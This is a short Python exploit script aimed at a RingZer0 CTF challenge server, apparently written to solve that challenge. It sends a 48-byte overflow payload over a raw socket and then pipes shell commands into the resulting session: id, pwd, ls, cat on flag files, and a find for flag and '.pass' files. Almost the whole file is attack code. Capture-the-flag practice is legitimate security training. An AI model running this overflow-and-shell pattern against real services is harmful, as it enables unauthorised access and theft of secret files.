#!/usr/bin/env python3
import select
import socket
import time

HOST = "challenges.ringzer0ctf.com"
PORT = 10181
MARK = "RZREMOTEAUTH_MARK_1783020300"

def recv_for(s, seconds):
    out = b""
    end = time.time() + seconds
    while time.time() < end:
        r, _, _ = select.select([s], [], [], 0.2)
        if not r:
            continue
        data = s.recv(4096)
        if not data:
            out += b"\n<EOF>\n"
            break
        out += data
    return out

with socket.create_connection((HOST, PORT), timeout=8) as s:
    banner = recv_for(s, 5)
    print("BANNER", repr(banner), flush=True)
    payload = b"A" * 48 + b"\n"
    s.sendall(payload)
    print("AFTER_OVERFLOW", repr(recv_for(s, 2)), flush=True)
    cmds = (
        f"echo {MARK}\n"
        "id\n"
        "pwd\n"
        "ls -la\n"
        "cat flag flag.txt .flag 2>/dev/null\n"
        "find / -maxdepth 3 -type f -iname '*flag*' -o -name '.pass' 2>/dev/null | head -20\n"
    ).encode()
    s.sendall(cmds)
    print("AFTER_CMDS", repr(recv_for(s, 8)), flush=True)
